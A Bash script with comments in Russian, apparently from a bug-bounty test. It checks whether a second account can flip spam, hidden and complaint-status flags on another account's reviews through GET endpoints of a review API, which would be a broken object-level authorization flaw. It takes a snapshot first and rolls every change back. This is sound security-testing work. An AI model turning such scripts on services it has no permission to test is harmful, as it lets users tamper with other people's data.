#!/usr/bin/env bash
# step13_switch_matrix.sh — Шаг 13: BOLA-write на оставшиеся GET-переключатели отзыва.
#
# pin-switch уже проверен (контроль 200, атака 403). Здесь:
#   spam-switch   -> переключает is_spam
#   hidden-switch -> переключает hidden (ВЛИЯЕТ НА ПУБЛИЧНОСТЬ — откат обязателен)
#   set-status    -> статус ЖАЛОБЫ (rating=0), значения 0..5
#
# Объекты — только свои (ACC1, фирма 96978, тестовые отзывы).
# Восстановление: снапшот до атаки + идемпотентный «догон» до снапшота
# (читаем состояние, если расходится — переключаем, но не более 3 раз).
# trap на EXIT гарантирует откат при обрыве канала.
#
# Usage: bash _tools/step13_switch_matrix.sh  -> _session/_tmp/step13_switch.txt
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
OUT="_session/_tmp/step13_switch.txt"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

T1="$MR_ACC1_JWT"; T2="$MR_ACC2_JWT"
FIRM=96978
RID=13386107      # обычный отзыв (rating 5) — для hidden/spam
CMP=13395737      # жалоба (rating 0) — для set-status

get_state(){ # get_state <rid> -> "pinned,hidden,is_spam,status"
  curl -s -m 30 -H "Authorization: Bearer $T1" -H "$H_BB" \
    "$API/review/index?ReviewSearch%5Bfirm_id%5D=$FIRM&per-page=50" -o /tmp/st.json
  RID="$1" python3 - <<'PY' 2>/dev/null
import json, os
rid = int(os.environ['RID'])
try:
    d = json.load(open('/tmp/st.json'))
except Exception:
    print("ERR"); raise SystemExit
items = d if isinstance(d, list) else (d.get('data') or [])
m = [x for x in items if x.get('id') == rid]
if not m: print("MISSING"); raise SystemExit
it = m[0]
print(f"{it.get('pinned')},{it.get('hidden')},{it.get('is_spam')},{it.get('status')}")
PY
}

dump(){ printf '    [%-22s] %s\n' "$1" "$(get_state "$2")" | tee -a "$OUT"; }

sw(){ # sw <token> <label> <path+query>
  printf -- '  %-48s ' "$2"
  curl -s -m 40 -g -H "Authorization: Bearer $1" -H "$H_BB" \
    "$API/$3" -o /tmp/sw2.json -w 'http=%{http_code} '
  python3 - <<'PY' | tee -a "$OUT"
import json
try:
    d=json.load(open('/tmp/sw2.json'))
    if isinstance(d,dict) and 'message' in d and 'review' not in d:
        print(str(d.get('message'))[:110])
    elif isinstance(d,dict) and 'review' in d:
        print("ok(review)")
    else:
        print(str(d)[:110])
except Exception:
    print(open('/tmp/sw2.json', encoding='utf-8', errors='replace').read()[:110])
PY
  sleep 1.5
}

restore_flag(){ # restore_flag <field> <target>
  local f="$1" want="$2" i=0
  while [ $i -lt 3 ]; do
    local cur; cur=$(get_state "$RID")
    local v; v=$(echo "$cur" | cut -d, -f"$([ "$f" = hidden ] && echo 2 || echo 3)")
    [ "$v" = "$want" ] && return 0
    log "    откат $f: $v -> $want, переключаю"
    curl -s -m 30 -g -H "Authorization: Bearer $T1" -H "$H_BB" \
      "$API/review/$( [ "$f" = hidden ] && echo hidden-switch || echo spam-switch )?id=$RID" -o /dev/null
    i=$((i+1)); sleep 1.2
  done
}

SNAP=$(get_state "$RID"); SNAP_H=$(echo "$SNAP" | cut -d, -f2); SNAP_S=$(echo "$SNAP" | cut -d, -f3)
SNAP_C=$(get_state "$CMP"); SNAP_CS=$(echo "$SNAP_C" | cut -d, -f4)

cleanup(){
  log ""
  log "### CLEANUP $(date -Is)"
  restore_flag hidden "$SNAP_H"
  restore_flag spam "$SNAP_S"
  log "    цель по снимку: hidden=$SNAP_H is_spam=$SNAP_S status(N компл.)=$SNAP_CS"
  dump "после cleanup (отзыв)" "$RID"
  dump "после cleanup (жалоба)" "$CMP"
  log "=== END $(date -Is) ==="
}
trap cleanup EXIT

log "=== STEP13 SWITCH MATRIX $(date -Is) ==="
log "отзыв=$RID  жалоба=$CMP  firm=$FIRM (ACC1). Атакующий=ACC2"
log ""
log "### S1. BASELINE"
dump "baseline (отзыв)" "$RID"
dump "baseline (жалоба)" "$CMP"
log ""
log "### S2. КОНТРОЛЬ spam-switch (ACC1 -> свой)"
sw "$T1" "spam-switch (свой, ACC1)" "review/spam-switch?id=$RID"
dump "после контроля" "$RID"
log ""
log "### S3. КОНТРОЛЬ hidden-switch (ACC1 -> свой)"
sw "$T1" "hidden-switch (свой, ACC1)" "review/hidden-switch?id=$RID"
dump "после контроля" "$RID"
log "    возвращаю оба флага перед атакой"
restore_flag hidden "$SNAP_H"
restore_flag spam "$SNAP_S"
dump "восстановлено" "$RID"
log ""
log "### S4. АТАКА spam-switch (ACC2 -> отзыв ACC1)"
sw "$T2" "spam-switch (ЧУЖОЙ, ACC2)" "review/spam-switch?id=$RID"
dump "после атаки" "$RID"
log ""
log "### S5. АТАКА hidden-switch (ACC2 -> отзыв ACC1)"
sw "$T2" "hidden-switch (ЧУЖОЙ, ACC2)" "review/hidden-switch?id=$RID"
dump "после атаки" "$RID"
log "    немедленный откат, чтобы отзыв не остался видимым"
restore_flag hidden "$SNAP_H"
restore_flag spam "$SNAP_S"
dump "после отката" "$RID"
log ""
log "### S6. set-status: контроль (ACC1 -> своя жалоба)"
sw "$T1" "set-status=1 (своя жалоба, ACC1)" "review/set-status?id=$CMP&status=1"
dump "после контроля (жалоба)" "$CMP"
log ""
log "### S7. set-status: АТАКА (ACC2 -> жалоба ACC1)"
sw "$T2" "set-status=5 (ЧУЖАЯ жалоба, ACC2)" "review/set-status?id=$CMP&status=5"
dump "после атаки (жалоба)" "$CMP"
log ""
log "### S8. возврат статуса жалобы в исходное"
sw "$T1" "set-status=$SNAP_CS (своя, ACC1)" "review/set-status?id=$CMP&status=$SNAP_CS"
dump "после отката (жалоба)" "$CMP"
log ""
log "ИНТЕРПРЕТАЦИЯ: 403 -> ownership есть; 200 + флаг изменился -> BOLA-write;"
log "                200 без изменения -> не находка"
